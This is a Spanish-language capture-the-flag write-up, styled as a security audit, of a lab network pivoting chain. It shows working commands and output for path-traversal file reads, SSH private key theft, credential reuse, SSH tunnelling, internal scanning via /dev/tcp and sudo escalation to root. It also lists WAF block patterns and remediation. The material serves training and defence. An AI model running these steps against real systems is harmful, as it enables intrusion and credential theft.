# BASTION CHAIN — Auditoría de Seguridad Black-Box

**Plataforma:** Whoami-Labs  
**Categoría:** Pivoting & Lateral Movement  
**Dificultad:** Insane (8/8)  
**Fecha de ejecución:** 20 de diciembre de 2026  
**Autor:** chifay  
**Objetivo inicial:** `10.10.2.10`  
**Alcance observado:** `10.10.2.0/24` (segmento corp) y `10.10.3.0/24` (segmento interno seguro)  
**Enfoque:** 100 % black-box — sin acceso a código fuente, Dockerfiles ni imágenes del laboratorio; solo enumeración y explotación remotas.  
**Resultado:** Compromiso total de la cadena de tres servidores y captura de la flag final.

![Validación de la flag en la plataforma](evidencias/validacion_flag.png)

*Captura de validación de la flag en la plataforma Whoami-Labs.*

---

## 1. Resumen ejecutivo

BASTION CHAIN simula una cadena de tres servidores repartidos en dos segmentos: un visor de documentos web (`www`), un bastión de salto (`bastion`) y un servidor seguro (`secure`) en la red interna. El único activo expuesto inicialmente en `10.10.2.10` es un servidor Apache con una aplicación PHP de visor de documentos ("Corp Docs") y SSH.

La aplicación web expone el parámetro `?page=` sin validación, lo que permite lectura arbitraria de archivos (LFI / path traversal). A través de esta vulnerabilidad se leyó `/home/webops/.ssh/id_rsa`, una clave privada SSH con permisos `0644` legible por el usuario del servidor web (`www-data`). Con esa clave se obtuvo acceso SSH como `webops` en `www`, donde el archivo oculto `~/.inventory` contenía credenciales en texto plano para `jump@bastion` (`10.10.2.20`).

El bastión es dual-homed (`10.10.2.20` / `10.10.3.20`) y su archivo `~/.next` contenía credenciales en texto plano para `auditor@secure` (`10.10.3.30`), el único host adicional descubierto en el segmento interno `10.10.3.0/24`. Mediante túneles SSH locales a través de `www` y del bastión se alcanzó `secure`, donde el usuario `auditor` disponía de `(ALL) NOPASSWD: ALL` en sudoers. Esto permitió escalar a `root` y leer `/root/flag.txt`.

**Flag final:** `PivotLabs{...}`

### Nivel de riesgo

| Indicador | Valoración |
|---|---|
| Riesgo global de la cadena | **Crítico** |
| Autenticación requerida para el primer acceso | Ninguna |
| Complejidad de explotación | Baja |
| Impacto | Compromiso total de `www`, `bastion` y `secure`; acceso a root y a la flag |
| Vector principal | LFI no autenticada → exfiltración de clave SSH → credenciales en texto plano → túnel SSH → sudo sin contraseña |

### Recomendaciones clave

1. Corregir la LFI con una lista blanca de documentos y validación canónica de rutas.
2. Rotar de inmediato la clave de `webops` y las contraseñas de `jump` y `auditor`; eliminar claves y credenciales expuestas.
3. Eliminar secretos en texto plano del disco (`.inventory`, `.next`) y usar un gestor de secretos o certificados SSH de corta duración.
4. Retirar `(ALL) NOPASSWD: ALL` de `auditor` y aplicar mínimo privilegio en `sudo`.
5. Restringir el reenvío SSH en el bastión (`AllowTcpForwarding`, `PermitOpen`), añadir MFA, ACLs por IP de origen y monitorización de túneles.

---

## 2. Alcance, entorno y metodología

### 2.1 Enfoque black-box

La auditoría se realizó exclusivamente desde la red, sin consultar el código fuente ni la configuración de los contenedores antes de la explotación. El código de `index.php` se obtuvo a través de la propia vulnerabilidad LFI, lo que constituye divulgación de código fuente desde la perspectiva del atacante y no acceso previo al mismo.

### 2.2 Actividades realizadas

- Descubrimiento de puertos y detección de servicios/versiones con Nmap.
- Descubrimiento de contenido web con `ffuf` y análisis manual de la aplicación.
- Pruebas de path traversal/LFI sobre el parámetro `?page=`.
- Exfiltración de archivos sensibles y de la clave privada SSH de `webops`.
- Acceso SSH y enumeración local de `www` (usuario, red, archivos, credenciales, SUID, servicios).
- Pivoting mediante reenvío de puertos SSH local (`ssh -L`) a través de `www` hacia el bastión.
- Enumeración del bastión, descubrimiento del segmento interno `10.10.3.0/24` y escaneo de puertos de `secure`.
- Segundo pivote SSH a través del bastión hacia `secure`.
- Enumeración de `sudo`, escalada a root y lectura de la flag.

### 2.3 Herramientas

`nmap 7.993`, `curl`, `ffuf`, `ssh`, `sshpass`, `ssh-keygen`, `python3`, `ping`, `bash` (`/dev/tcp`), `qterminal` (captura de evidencia visual).

### 2.4 Nota sobre el origen de la auditoría

El host de auditoría (Kali) tiene la dirección `10.10.2.1` en el segmento `10.10.2.0/24`. El acceso al segmento interno `10.10.3.0/24` se realizó exclusivamente a través del bastión mediante túneles SSH, siguiendo la cadena prevista del laboratorio.

---

## 3. Topología observada

| Host | Interfaces / IP | Rol | Servicios expuestos | Usuario comprometido |
|---|---|---|---|---|
| Kali (auditor) | `10.10.2.1/24` | Origen de auditoría | — | `chifay` |
| `www` | `10.10.2.10/24` (corp), `10.10.1.10/24` (DMZ) | Visor de documentos web | `22/tcp` OpenSSH 8.9p1 Ubuntu 3ubuntu0.17, `80/tcp` Apache httpd 2.4.52 (Ubuntu) | `webops` |
| `bastion` | `10.10.2.20/24` (corp), `10.10.3.20/24` (secure) | Bastión de salto | `22/tcp` OpenSSH 8.9p1 Ubuntu 3ubuntu0.17 | `jump` |
| `secure` | `10.10.3.30/24` (secure) | Servidor seguro / flag | `22/tcp` OpenSSH 8.9p1 Ubuntu 3ubuntu0.17 | `auditor` → `root` |

```
Segmento Corp 10.10.2.0/24                          Segmento Secure 10.10.3.0/24
┌────────────────────────────────────────────┐       ┌──────────────────────────────┐
│  Kali (10.10.2.1)                          │       │                              │
│      │ HTTP/80 (LFI)                       │       │   secure (10.10.3.30)        │
│      ▼                                     │       │   SSH/22 · /root/flag.txt    │
│  www (10.10.2.10) ──SSH/22──► bastion      │       │        ▲                     │
│  eth0 DMZ: 10.10.1.10        10.10.2.20    │       │        │ SSH/22 vía túnel    │
│                              eth1: 10.10.3.20 ──────┼────────┘                     │
└────────────────────────────────────────────┘       └──────────────────────────────┘
```

**Ruta de compromiso:** `Kali (10.10.2.1)` → `www (10.10.2.10)` → `bastion (10.10.2.20 / 10.10.3.20)` → `secure (10.10.3.30)`.

---

## 4. Cadena de ataque

| Fase | Acción | Resultado |
|---|---|---|
| 1. Reconocimiento | Nmap y análisis HTTP sobre `10.10.2.10` | `22/tcp` SSH y `80/tcp` Apache; app "Corp Docs" con `?page=` |
| 2. Explotación web | Path traversal en `?page=` | Lectura de `/etc/passwd` y del código de `index.php` |
| 3. Exfiltración | Lectura de `/home/webops/.ssh/id_rsa` | Clave privada SSH de `webops` (archivo `0644`) |
| 4. Foothold | SSH como `webops` a `10.10.2.10` | Acceso a `www`; lectura de `~/.inventory` |
| 5. Pivote 1 | Túnel SSH local a través de `www` hacia `10.10.2.20:22` | Acceso a `bastion` como `jump`; lectura de `~/.next` |
| 6. Descubrimiento | Ping sweep y escaneo de puertos desde `bastion` | Hosts `10.10.3.1`, `.20`, `.30`; `secure` solo expone `22/tcp` |
| 7. Pivote 2 | Túnel SSH local a través de `bastion` hacia `10.10.3.30:22` | Acceso a `secure` como `auditor` |
| 8. Privilege escalation | `sudo -l` y `sudo cat /root/flag.txt` | `uid=0(root)` y flag final |

---

## 5. Fases detalladas

### 5.1 Reconocimiento de `10.10.2.10`

Se realizó un escaneo completo de puertos TCP y detección de servicios:

```bash
nmap -Pn -sT -p- --min-rate 2000 -T4 10.10.2.10 -oN nmap_all.txt
nmap -Pn -sT -sV -sC -p22,80 10.10.2.10 -oN nmap_sv.txt
```

Resultado relevante:

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.17 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Corp Docs
```

La aplicación web se presentaba como **Corporate Document Viewer** y enlazaba a `?page=welcome.txt` y `?page=status.txt`:

```bash
curl -s http://10.10.2.10/ | grep -E '<title>|page='
```

```html
<head><title>Corp Docs</title></head>
<p>Use ?page= to open internal documents.</p>
<li><a href="?page=welcome.txt">welcome.txt</a></li>
<li><a href="?page=status.txt">status.txt</a></li>
```

El descubrimiento de contenido con `ffuf` contra el diccionario `common.txt` de `dirb` confirmó `index.php` (200) y recursos protegidos (403):

```bash
ffuf -u http://10.10.2.10/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403 -t 50
```

```
.htaccess               [Status: 403, Size: 275]
.hta                    [Status: 403, Size: 275]
index.php               [Status: 200, Size: 279]
.htpasswd               [Status: 403, Size: 275]
server-status           [Status: 403, Size: 275]
```

**Evidencia visual:** [`evidencias/evidencia_1_recon_lfi.png`](evidencias/evidencia_1_recon_lfi.png)

![Evidencia 1 — Reconocimiento y LFI](evidencias/evidencia_1_recon_lfi.png)

*Evidencia 1. Reconocimiento de `10.10.2.10`, confirmación de la aplicación Corp Docs, lectura de `/etc/passwd` mediante `?page=` y exfiltración de la clave privada de `webops`.*

---

### 5.2 LFI / Path Traversal en `?page=`

El parámetro `page` se pasaba directamente a funciones de archivo de PHP. La prueba con una ruta absoluta devolvió el contenido de `/etc/passwd`:

```bash
curl -s "http://10.10.2.10/?page=../../../../etc/passwd" | tail -3
```

```
systemd-timesync:x:104:105:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
webops:x:1000:1000::/home/webops:/bin/bash
```

La lectura de `/var/www/html/index.php` a través de la propia LFI reveló el código vulnerable:

```php
<?php
if (isset($_GET['page'])) {
    $file = $_GET['page'];
    if (file_exists($file)) {
        readfile($file);
        exit;
    }
}
?>
```

No existe lista blanca, normalización de ruta (`realpath`) ni comprobación de que el archivo permanezca dentro del directorio de documentos. `readfile()` se ejecuta con el usuario del servidor web (`www-data`), por lo que la lectura está limitada a archivos legibles por ese usuario. Se comprobó que `/etc/shadow` devolvía una respuesta 200 con 0 bytes (sin contenido), confirmando que el proceso no tenía privilegios de root.

La clave privada de `webops` sí era legible por `www-data` debido a una asignación de permisos incorrecta:

```
-rw-r--r-- 1 webops webops 1811 /home/webops/.ssh/id_rsa
drwxr-xr-x 2 webops webops      /home/webops/.ssh
```

La exfiltración se realizó con:

```bash
curl -s "http://10.10.2.10/?page=/home/webops/.ssh/id_rsa" -o loot/webops_id_rsa
chmod 600 loot/webops_id_rsa
ssh-keygen -y -f loot/webops_id_rsa >/dev/null && echo "clave SSH valida"
```

La clave se validó correctamente (`clave SSH valida`) y permitió autenticarse como `webops` en `10.10.2.10`.

---

### 5.3 Foothold en `www` y búsqueda de credenciales

```bash
ssh -i loot/webops_id_rsa webops@10.10.2.10 'id; hostname; ip -brief addr; ls -la'
```

Resultado:

```
uid=1000(webops) gid=1000(webops) groups=1000(webops)
www
lo               UNKNOWN        127.0.0.1/8 ::1/128
eth0@if21        UP             10.10.1.10/24
eth1@if22        UP             10.10.2.10/24
```

En el directorio home de `webops` destacaba el archivo oculto `.inventory` (permisos `0600`, propietario `webops`), legible tras el acceso SSH:

```bash
cat ~/.inventory
```

```
bastion=bastion
user=jump
pass=[REDACTED]
```

Se enumeraron también servicios en escucha (`22/tcp` y `80/tcp`), binarios SUID estándar y la ausencia de `sudo` en `www`; no se identificó una ruta local de escalada en este host. El camino era el movimiento lateral hacia el bastión.

**Evidencia visual:** [`evidencias/evidencia_2_www_bastion.png`](evidencias/evidencia_2_www_bastion.png)

![Evidencia 2 — Acceso a www y salto al bastión](evidencias/evidencia_2_www_bastion.png)

*Evidencia 2. Acceso SSH como `webops`, lectura de `~/.inventory`, creación del túnel local hacia el bastión, enumeración de interfaces y lectura de `~/.next`.*

---

### 5.4 Pivote 1: de `www` a `bastion`

Como `www` tenía conectividad con `10.10.2.0/24`, se creó un reenvío de puertos SSH local para alcanzar el SSH del bastión (`10.10.2.20:22`) a través de `www`:

```bash
ssh -i loot/webops_id_rsa -f -N -L 127.0.0.1:2222:10.10.2.20:22 webops@10.10.2.10
```

A continuación se accedió al bastión con las credenciales de `.inventory`:

```bash
sshpass -p '[REDACTED]' ssh -p 2222 jump@127.0.0.1 \
  'hostname; ip -brief addr; cat ~/.next'
```

Resultado:

```
bastion
lo               UNKNOWN        127.0.0.1/8 ::1/128
eth0@if19        UP             10.10.2.20/24
eth1@if20        UP             10.10.3.20/24
secure=secure
user=auditor
pass=[REDACTED]
```

El bastión es dual-homed y actúa como puente entre el segmento corp (`10.10.2.0/24`) y el segmento interno (`10.10.3.0/24`). El archivo `~/.next` contenía las credenciales en texto plano de `auditor` para el host `secure`.

---

### 5.5 Descubrimiento del segmento interno `10.10.3.0/24`

Desde el bastión se consultó `/etc/hosts` y se realizó un barrido de ping y un escaneo de puertos:

```bash
cat /etc/hosts | grep 10.10.3
```

```
10.10.3.30 secure
10.10.3.20 bastion
```

```bash
for i in $(seq 1 254); do
  (ping -c1 -W1 10.10.3.$i >/dev/null 2>&1 && echo "UP 10.10.3.$i") &
done; wait
```

```
UP 10.10.3.1
UP 10.10.3.20
UP 10.10.3.30
```

El escaneo de puertos de `10.10.3.30` desde el bastión mostró únicamente el puerto 22 abierto:

```bash
for p in $(seq 1 1024); do
  (echo >/dev/tcp/10.10.3.30/$p) 2>/dev/null && echo "open $p"
done
```

```
open 22
```

Se verificó además, mediante un escaneo completo de los 65535 puertos TCP con Python desde el bastión, que `10.10.3.30` solo exponía `22/tcp`. Del mismo modo, un escaneo completo de `10.10.2.20` desde `www` confirmó que el bastión solo exponía `22/tcp`.

**Evidencia visual:** [`evidencias/evidencia_3_red_interna_secure.png`](evidencias/evidencia_3_red_interna_secure.png)

![Evidencia 3 — Descubrimiento de red interna y acceso a secure](evidencias/evidencia_3_red_interna_secure.png)

*Evidencia 3. Descubrimiento de `10.10.3.0/24` desde el bastión, confirmación de `secure` (`10.10.3.30`) y del puerto `22/tcp`, creación del túnel hacia `secure` y acceso como `auditor`.*

---

### 5.6 Pivote 2: de `bastion` a `secure`

Se creó un segundo túnel local a través del bastión para alcanzar `10.10.3.30:22`:

```bash
nohup sshpass -p '[REDACTED]' ssh -p 2222 \
  -N -L 127.0.0.1:2223:10.10.3.30:22 jump@127.0.0.1 >/dev/null 2>&1 &
```

Y se accedió a `secure` con las credenciales de `.next`:

```bash
sshpass -p '[REDACTED]' ssh -p 2223 auditor@127.0.0.1 'id; hostname'
```

```
uid=1000(auditor) gid=1000(auditor) groups=1000(auditor)
secure
```

---

### 5.7 Escalada de privilegios y captura de la flag

La enumeración de `sudo` como `auditor` mostró una configuración excesivamente permisiva:

```bash
sshpass -p '[REDACTED]' ssh -p 2223 auditor@127.0.0.1 'sudo -l'
```

```
Matching Defaults entries for auditor on secure:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User auditor may run the following commands on secure:
    (ALL) NOPASSWD: ALL
```

La escalada a root y la lectura de la flag fueron inmediatas:

```bash
sshpass -p '[REDACTED]' ssh -p 2223 auditor@127.0.0.1 \
  'id; sudo id; sudo ls -l /root/flag.txt; sudo cat /root/flag.txt'
```

```
uid=1000(auditor) gid=1000(auditor) groups=1000(auditor)
uid=0(root) gid=0(root) groups=0(root)
-r-------- 1 root root 34 Dec 20 16:44 /root/flag.txt
PivotLabs{...}
```

**Evidencia visual:** [`evidencias/evidencia_4_privesc_flag.png`](evidencias/evidencia_4_privesc_flag.png)

![Evidencia 4 — Escalada de privilegios y flag final](evidencias/evidencia_4_privesc_flag.png)

*Evidencia 4. `sudo -l` con `(ALL) NOPASSWD: ALL`, confirmación de `uid=0(root)` y lectura de `/root/flag.txt`.*

---

## 6. Hallazgos de seguridad

| ID | Hallazgo | Severidad | CWE | Activo | Evidencia |
|---|---|---|---|---|---|
| F-01 | Lectura arbitraria de archivos (LFI / path traversal) en `index.php?page=` | **Crítica** (cadena) / 7.5 Alta (LFI base) | CWE-22, CWE-73, CWE-552 | `www` (`10.10.2.10`) | Evidencia 1 |
| F-02 | Clave privada SSH de `webops` legible por `www-data` (`id_rsa` 0644, `.ssh` 0755) | **Crítica** | CWE-522, CWE-732 | `www` | Evidencia 1 |
| F-03 | Credenciales en texto plano en `~/.inventory` y `~/.next` | **Alta** | CWE-312, CWE-522 | `www`, `bastion` | Evidencias 2 y 3 |
| F-04 | `sudo` sin contraseña con privilegios totales: `(ALL) NOPASSWD: ALL` | **Crítica** | CWE-250, CWE-269 | `secure` | Evidencia 4 |
| F-05 | Reenvío SSH y movimiento lateral sin restricciones a través del bastión | **Alta** (arquitectura) | CWE-284, CWE-923 | `bastion` / segmentación | Evidencias 2 y 3 |
| F-06 | Divulgación de versiones, HTTP sin TLS y ausencia de cabeceras de seguridad | **Baja** | CWE-200, CWE-319, CWE-693 | `www` | Reconocimiento |

### F-01 — LFI / lectura arbitraria de archivos en `index.php?page=`

- **Descripción:** el parámetro `page` se pasa sin validación a `file_exists()` y `readfile()`, aceptando rutas absolutas y secuencias `../`.
- **Impacto:** divulgación no autenticada de cualquier archivo legible por `www-data`. En este caso permitió leer el código fuente, `/etc/passwd` y, críticamente, la clave privada SSH de `webops`, lo que condujo al compromiso remoto del servidor web.
- **Remediación:** sustituir el acceso directo por una lista blanca de documentos permitidos; normalizar con `realpath()` y comprobar que la ruta resuelta está dentro del directorio base; no usar `readfile()` con entrada del usuario; configurar `open_basedir` en PHP; ejecutar la aplicación con un usuario dedicado sin acceso a directorios home.

### F-02 — Clave privada SSH de `webops` expuesta y con permisos inseguros

- **Descripción:** `/home/webops/.ssh/id_rsa` tenía permisos `0644` y el directorio `.ssh` `0755`, permitiendo que `www-data` leyera la clave a través de la LFI. La clave estaba autorizada para el acceso SSH de `webops`.
- **Impacto:** acceso autenticado como `webops` en `www`; lectura de `.inventory`; punto de partida del pivoting.
- **Remediación:** retirar claves privadas de servidores que no las necesiten; usar claves por host o certificados SSH de corta duración; permisos `0600` para claves y `0700` para `.ssh`; rotar la clave expuesta y revisar `authorized_keys`; monitorizar el acceso a archivos de claves.

### F-03 — Credenciales en texto plano en archivos ocultos

- **Descripción:** `~/.inventory` en `www` contenía usuario y contraseña de `jump@bastion`; `~/.next` en `bastion` contenía usuario y contraseña de `auditor@secure`.
- **Impacto:** reutilización de credenciales y movimiento lateral directo al bastión y al servidor seguro. El bastión, concebido como protección de la red interna, se convirtió en el camino hacia ella.
- **Remediación:** eliminar credenciales en texto plano; usar un gestor de secretos o credenciales efímeras; autenticación SSH por certificados; MFA en el bastión; rotar todas las credenciales; auditar periódicamente los directorios home en busca de secretos.

### F-04 — `sudo` sin contraseña con privilegios totales en `secure`

- **Descripción:** el usuario `auditor` puede ejecutar cualquier comando como root sin contraseña (`(ALL) NOPASSWD: ALL`).
- **Impacto:** escalada local trivial a `root`; lectura de `/root/flag.txt`; compromiso total del servidor seguro.
- **Remediación:** eliminar `NOPASSWD: ALL`; aplicar mínimo privilegio con reglas específicas en `/etc/sudoers.d`; exigir contraseña/MFA; registrar y alertar sobre el uso de `sudo`; restringir `SETENV`/`NOEXEC`; revisar si la cuenta necesita `sudo` en absoluto.

### F-05 — Reenvío SSH y movimiento lateral sin restricciones a través del bastión

- **Descripción:** el bastión acepta SSH desde el segmento corp y permite reenvío de puertos local (`-L`) hacia el segmento interno por defecto. No se observaron restricciones de destino (`PermitOpen`), MFA ni controles que limiten el pivoting una vez obtenidas las credenciales de `jump`.
- **Impacto:** un atacante que comprometa `www` y obtenga las credenciales del bastión puede atravesar la segmentación y alcanzar `secure:22` en `10.10.3.0/24`.
- **Remediación:** deshabilitar o restringir `AllowTcpForwarding` (`no`, o `local` solo si es imprescindible); usar `PermitOpen` para limitar destinos aprobados; `AllowAgentForwarding no`; `GatewayPorts no`; ACLs de red entre segmentos; MFA y restricción por IP de origen; PAM/jump host con grabación de sesión; monitorización de túneles y conexiones laterales.

### F-06 — Divulgación de versiones y endurecimiento web insuficiente

- **Descripción:** HTTP sin TLS, cabecera `Server: Apache/2.4.52 (Ubuntu)` expuesta y ausencia de cabeceras de seguridad (CSP, X-Frame-Options, X-Content-Type-Options, HSTS, Referrer-Policy).
- **Impacto:** bajo; facilita el reconocimiento y expone el tráfico a intercepción.
- **Remediación:** HTTPS con HSTS, cabeceras de seguridad, `ServerTokens Prod` y `ServerSignature Off`, mantener Apache actualizado, restringir `server-status` a localhost y eliminar archivos innecesarios.

---

## 7. Mapeo MITRE ATT&CK

| Táctica | Técnica | ID | Uso en la auditoría |
|---|---|---|---|
| Reconnaissance | Active Scanning: Vulnerability Scanning | T1595.002 | Nmap y ffuf sobre `10.10.2.10` |
| Initial Access | Exploit Public-Facing Application | T1190 | LFI en `index.php?page=` |
| Discovery | File and Directory Discovery | T1083 | Lectura de `/etc/passwd`, `index.php`, `.inventory`, `.next` |
| Credential Access | Unsecured Credentials: Private Keys | T1552.004 | Exfiltración de `id_rsa` de `webops` |
| Credential Access | Unsecured Credentials: Credentials In Files | T1552.001 | Credenciales en `.inventory` y `.next` |
| Discovery | Remote System Discovery | T1018 | `/etc/hosts`, ping sweep de `10.10.3.0/24` |
| Discovery | Network Service Discovery | T1046 | Nmap, escaneo con `/dev/tcp` y Python |
| Lateral Movement | Remote Services: SSH | T1021.004 | SSH a `www`, `bastion` y `secure` |
| Command and Control / Lateral Movement | Protocol Tunneling | T1572 | Túneles SSH locales (`-L`) a través de `www` y `bastion` |
| Privilege Escalation | Abuse Elevation Control Mechanism: Sudo | T1548.003 | `sudo -l`, `sudo id`, `sudo cat /root/flag.txt` |
| Discovery | System Information Discovery | T1082 | `id`, `hostname`, `ip addr`, `uname` |
| Collection | Data from Local System | T1005 | Lectura de `/root/flag.txt` |

---

## 8. Remediación priorizada

### Inmediata (0–24 h)

1. **Rotar secretos:** revocar la clave SSH de `webops`, rotar las contraseñas de `jump` y `auditor`, eliminar claves no autorizadas de `authorized_keys` e invalidar sesiones activas.
2. **Mitigar la LFI:** aplicar un parche urgente o una regla WAF que bloquee `../`, rutas absolutas, `php://` y nombres sensibles (`id_rsa`, `passwd`) en `page`; retirar temporalmente el visor si no se puede parchear.
3. **Retirar `NOPASSWD: ALL`** de `auditor` en `secure`.
4. **Eliminar `.inventory` y `.next`** y cualquier otro secreto en texto plano.

### Corto plazo (1–7 días)

5. Reescribir el visor de documentos con lista blanca, `realpath()` y verificación de directorio base; añadir `open_basedir`.
6. Corregir permisos: `id_rsa` `0600`, `.ssh` `0700`; retirar claves privadas del servidor web.
7. Endurecer el bastión: `AllowTcpForwarding no` o `PermitOpen` restringido, `AllowAgentForwarding no`, MFA, ACLs por IP de origen, registro de sesiones.
8. Revisar la segmentación: limitar el acceso SSH desde el segmento corp/web al bastión y desde el bastión a `10.10.3.0/24` únicamente a los destinos necesarios.
9. Habilitar detección: alertas por patrones de LFI en Apache, accesos a `.ssh`/archivos de credenciales, uso de `sudo` y túneles SSH.

### Largo plazo

10. Implantar gestión centralizada de secretos y certificados SSH de corta duración (zero standing privileges).
11. Incorporar revisión de código seguro, SAST/DAST y pruebas de validación de entrada en el ciclo de desarrollo.
12. Realizar ejercicios periódicos de red team/blue team para validar detección y respuesta ante pivoting.

---

## 9. Mapeo NIST CSF 2.0 (resumen)

| Función | Acción recomendada |
|---|---|
| **GOVERN (GV)** | Definir política de gestión de secretos, mínimo privilegio y segmentación; asignar responsables. |
| **IDENTIFY (ID)** | Inventariar activos, cuentas, claves SSH y credenciales almacenadas en los servidores. |
| **PROTECT (PR)** | MFA en bastión, certificados SSH efímeros, permisos correctos, `sudo` restringido, TLS y cabeceras. |
| **DETECT (DE)** | Monitorizar LFI, accesos a archivos sensibles, conexiones SSH laterales y uso anómalo de `sudo`. |
| **RESPOND (RS)** | Protocolo de rotación de credenciales, revocación de claves, aislamiento de hosts y análisis forense. |
| **RECOVER (RC)** | Reconstruir hosts comprometidos, validar segmentación y restaurar servicios desde imágenes confiables. |

---

## 10. Conclusión

La cadena de compromiso se sostiene sobre tres debilidades encadenadas: una lectura arbitraria de archivos sin autenticación en la aplicación web, una clave privada SSH legible por el servidor web y credenciales en texto plano almacenadas en los directorios home de los administradores. El bastión, que debería actuar como frontera hacia la red interna, permitió el pivoting con las credenciales obtenidas y sin controles adicionales de reenvío o MFA. Finalmente, una regla de `sudo` excesivamente permisiva en `secure` convirtió el acceso como `auditor` en un compromiso total como `root`.

La flag final obtenida fue:

```
PivotLabs{...}
```

---

## Anexo A — Comandos utilizados

```bash
# Reconocimiento
ip route get 10.10.2.10
nmap -Pn -sT -p- --min-rate 2000 -T4 10.10.2.10 -oN nmap_all.txt
nmap -Pn -sT -sV -sC -p22,80 10.10.2.10 -oN nmap_sv.txt
curl -si http://10.10.2.10/
curl -s http://10.10.2.10/ | grep -E '<title>|page='
curl -s "http://10.10.2.10/?page=welcome.txt"
curl -s "http://10.10.2.10/?page=status.txt"
ffuf -u http://10.10.2.10/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403 -t 50

# LFI y exfiltración de la clave SSH
curl -s "http://10.10.2.10/?page=../../../../etc/passwd"
curl -s "http://10.10.2.10/?page=/var/www/html/index.php"
curl -s "http://10.10.2.10/?page=/home/webops/.ssh/id_rsa" -o loot/webops_id_rsa
chmod 600 loot/webops_id_rsa
ssh-keygen -y -f loot/webops_id_rsa >/dev/null && echo "clave SSH valida"

# Foothold en www
ssh -i loot/webops_id_rsa webops@10.10.2.10 'id; hostname; ip -brief addr; ls -la; cat ~/.inventory'

# Pivote 1: www -> bastion
ssh -i loot/webops_id_rsa -f -N -L 127.0.0.1:2222:10.10.2.20:22 webops@10.10.2.10
sshpass -p '[REDACTED]' ssh -p 2222 jump@127.0.0.1 \
  'hostname; ip -brief addr; cat ~/.next; cat /etc/hosts'

# Descubrimiento del segmento interno
sshpass -p '[REDACTED]' ssh -p 2222 jump@127.0.0.1 \
  'for i in $(seq 1 254); do (ping -c1 -W1 10.10.3.$i >/dev/null 2>&1 && echo "UP 10.10.3.$i") & done; wait' | sort
sshpass -p '[REDACTED]' ssh -p 2222 jump@127.0.0.1 \
  'for p in $(seq 1 1024); do (echo >/dev/tcp/10.10.3.30/$p) 2>/dev/null && echo "open $p"; done'

# Pivote 2: bastion -> secure
nohup sshpass -p '[REDACTED]' ssh -p 2222 \
  -N -L 127.0.0.1:2223:10.10.3.30:22 jump@127.0.0.1 >/dev/null 2>&1 &

# Acceso a secure
sshpass -p '[REDACTED]' ssh -p 2223 auditor@127.0.0.1 'id; hostname'

# Escalada y flag
sshpass -p '[REDACTED]' ssh -p 2223 auditor@127.0.0.1 'sudo -l'
sshpass -p '[REDACTED]' ssh -p 2223 auditor@127.0.0.1 \
  'id; sudo id; sudo ls -l /root/flag.txt; sudo cat /root/flag.txt'
```

## Anexo B — Credenciales comprometidas (entorno de laboratorio)

> **Versión pública sanitizada.** Las contraseñas y el valor interno de la flag se sustituyeron por `[REDACTED]` y `PivotLabs{...}` en el texto, y se difuminaron en las capturas de evidencia.

| Host | Usuario | Secreto | Origen | Acción requerida |
|---|---|---|---|---|
| `www` (`10.10.2.10`) | `webops` | Clave privada SSH | `/home/webops/.ssh/id_rsa` (0644) vía LFI | Revocar y rotar |
| `bastion` (`10.10.2.20`) | `jump` | `[REDACTED]` | `~/.inventory` en `www` | Rotar |
| `secure` (`10.10.3.30`) | `auditor` | `[REDACTED]` | `~/.next` en `bastion` | Rotar |

> Estas credenciales pertenecen al laboratorio y deben considerarse comprometidas. En un entorno real deben rotarse de inmediato y nunca reutilizarse.

## Anexo C — Evidencias y archivos

| Archivo | Descripción |
|---|---|
| `BASTION_CHAIN_Writeup.pdf` | Informe completo en PDF (A4) con evidencias visuales |
| `BASTION_CHAIN_Writeup.md` | Fuente del informe en Markdown (versión pública sanitizada) |
| `BASTION_CHAIN_Writeup.html` | Versión HTML con estilos |
| `evidencias/evidencia_1_recon_lfi.png` | Reconocimiento, LFI y exfiltración de la clave SSH |
| `evidencias/evidencia_2_www_bastion.png` | Acceso a `www`, `.inventory`, túnel y `.next` en el bastión (credenciales difuminadas) |
| `evidencias/evidencia_3_red_interna_secure.png` | Descubrimiento de `10.10.3.0/24`, escaneo y acceso a `secure` (contraseñas difuminadas) |
| `evidencias/evidencia_4_privesc_flag.png` | `sudo -l`, root y flag final (contraseñas y flag difuminadas) |
| `evidencias/validacion_flag.png` | Captura de validación de la flag en la plataforma (valor interno difuminado) |
| `README.md` | Índice del paquete público |

## Anexo D — Flag

```
PivotLabs{...}
```
